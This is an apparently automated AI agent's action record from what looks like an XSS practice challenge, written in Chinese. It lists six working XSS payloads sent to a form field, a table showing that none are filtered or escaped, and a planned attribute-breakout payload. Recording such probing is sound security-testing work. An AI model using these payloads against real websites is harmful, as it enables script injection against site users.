# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 6个payload全部原样回显，无过滤，记录证据后收口

## Params

```json
{"@action":"output_evidence","evidence":"\n## 过滤边界确认结果\n\n**注入点**: POST /page, 参数 `solution`, 回显位置 `\u003cinput type=text name=solution value=\"{USER_INPUT}\"\u003e`\n\n**探测Payload组合** (单次请求包含全部6个向量，以 `||` 分隔):\n```\n\u003e\u003cscript\u003ealert('XSS')\u003c/script\u003e||IMG\u003e\u003cimg src=x onerror=alert('XSS')\u003e||SVG\u003e\u003csvg onload=alert('XSS')\u003e||A\u003e\u003ca href=\"javascript:alert('XSS')\"\u003eclick\u003c/a\u003e||INPUT\u003e\u003cinput autofocus onfocus=alert('XSS')\u003e||DETAILS\u003e\u003cdetails open ontoggle=alert('XSS')\u003e\n```\n\n**响应体中各关键词存活状态**:\n| 关键词 | 原样存在 | 被过滤/转义 |\n|--------|---------|------------|\n| `\u003cscript\u003e` | ✓ | 否 |\n| `onerror` | ✓ | 否 |\n| `onload` | ✓ | 否 |\n| `javascript:` | ✓ | 否 |\n| `onfocus` | ✓ | 否 |\n| `ontoggle` | ✓ | 否 |\n| `alert('XSS')` | ✓ | 否 |\n| `\u003c` `\u003e` `=` `\"` | ✓ | 否 |\n\n**结论**: 服务端对 HTML 标签、事件属性名、javascript: 协议、引号、尖括号均无任何过滤或转义。被过滤关键词集合为空集。\n\n**注入上下文约束**: 用户输入位于 `value=\"...\"` 双引号属性内，payload 需先以 `\"` 闭合属性，再注入可执行标签。页面响应显示 \"Failed! Try again!\"（服务端验证逻辑拒绝），说明存在服务端答案校验，但不影响 XSS 执行——属性闭合后注入的标签仍会被浏览器解析执行。\n\n**下一步攻击向量**: `\"\u003e\u003csvg onload=alert('XSS')\u003e` — 闭合value属性并注入SVG onload事件。","human_readable_thought":"6个payload全部原样回显，无过滤，记录证据后收口","identifier":"payload_filter_probe_result","next_movements":[{"content":"完成6个payload探测确认无过滤","id":"confirm_filter_boundary","op":"add"},{"content":"完成6个payload探测确认无过滤","id":"confirm_filter_boundary","op":"done"}]}
```

